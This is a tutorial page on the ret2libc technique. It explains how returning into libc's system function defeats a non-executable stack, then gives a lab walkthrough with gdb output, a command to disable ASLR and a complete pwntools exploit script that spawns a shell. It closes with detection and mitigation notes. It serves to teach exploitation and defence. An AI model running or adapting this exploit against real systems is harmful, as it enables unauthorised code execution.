# ret2libc (Return-into-libc)

> Defeat a non-executable stack by overwriting the return address with the address of an existing library function (e.g. `system`) and faking its arguments — no injected shellcode needed.

## Mechanism

!!! note "Why it works"
    Data Execution Prevention / NX marks the stack non-executable, so classic
    "inject shellcode on the stack and jump to it" fails. But NX does **not**
    stop you from redirecting control to code that is *already* executable —
    namely libc, which is mapped `r-x` in every process. The return-address
    overwrite still works; you just point it at a *useful function* instead of at
    your bytes.

    The key is the calling convention. After a stack overflow smashes the saved
    return address, the stack you control becomes the callee's frame. On 32-bit
    cdecl, when `ret` transfers into `system`, the stack looks exactly like a
    normal call: `[ &system ][ fake return addr ][ &"/bin/sh" ]`, so `system`
    reads its argument from where it expects. The invariant exploited: *control
    flow plus a forged frame is enough; the code need not be ours.* Chaining
    several library calls this way (each `ret` flowing into the next) generalizes
    to **ROP**.

## Walkthrough

!!! warning "Lab only"
    Use a deliberately vulnerable binary you own. 32-bit no-PIE example with ASLR
    off to keep addresses fixed; defeating ASLR is a separate step (info leak).

**1. Target.** A program with a stack overflow, NX on:

```text
$ checksec --file=./vuln
Arch:     i386-32-little
NX:       NX enabled          <- can't run stack shellcode
PIE:      No PIE               <- libc/binary base predictable
$ echo 0 | sudo tee /proc/sys/kernel/randomize_va_space   # ASLR off (lab)
```

**2. Find the building blocks** — `system`, and a `"/bin/sh"` string (libc has one):

```text
$ gdb -q ./vuln
(gdb) break main
(gdb) run
(gdb) print system
$1 = {<text variable>} 0xf7e10360 <system>
(gdb) find &system, +9999999, "/bin/sh"
0xf7f5a9cb
1 pattern found.
```

**3. Find the overflow offset** to the saved return address:

```text
(gdb) run $(cyclic 200)
... crash ...
(gdb) print $eip            # = 0x6161616c  -> cyclic_find
offset = 112
```

**4. Build the payload:** `padding | &system | fake_ret | &"/bin/sh"`.

```python
from pwn import *
elf  = ELF("./vuln")
libc = elf.libc                      # resolves the linked libc
system  = libc.symbols["system"]
binsh   = next(libc.search(b"/bin/sh\x00"))

payload  = b"A" * 112                # to saved return address
payload += p32(system)               # ret -> system
payload += p32(0xdeadbeef)           # system's "return address" (unused)
payload += p32(binsh)                # system's arg: char *command
p = process("./vuln"); p.sendline(payload); p.interactive()
```

**Expected result:**

```text
$ python3 exploit.py
[+] Starting local process './vuln'
[*] Switching to interactive mode
$ id
uid=1000(user) ... 
```

`system("/bin/sh")` runs from libc's own executable mapping, so NX is irrelevant.

!!! note "x86-64 difference"
    The SysV AMD64 ABI passes the first argument in `rdi`, not on the stack, so a
    pure ret2libc needs a `pop rdi ; ret` gadget to load `&"/bin/sh"` into `rdi`
    before returning into `system` — i.e. it becomes a small ROP chain.

## Detection

- A return target inside libc that is *not* a normal call site, a stack pivot, or
  arguments that point into libc string data are signatures for CFI/stack-canary
  instrumentation and some EDRs.

## Mitigation

- **Stack canaries** detect the linear overwrite before `ret`.
- **ASLR/PIE** randomizes libc base, so addresses must be leaked first.
- **CFI / shadow stacks (Intel CET):** a shadow stack catches the corrupted
  return address; forward-edge CFI rejects calls to non-entry points.
- The general lineage continues into full **ROP** when single calls aren't enough.

## References

- nergal. *The advanced return-into-lib(c) exploits (PaX case study).* Phrack 58:4
  — <https://phrack.org/issues/58/4.html>
- Solar Designer. *Getting around non-executable stack (and fix)*, Bugtraq 1997 —
  <https://seclists.org/bugtraq/1997/Aug/63>
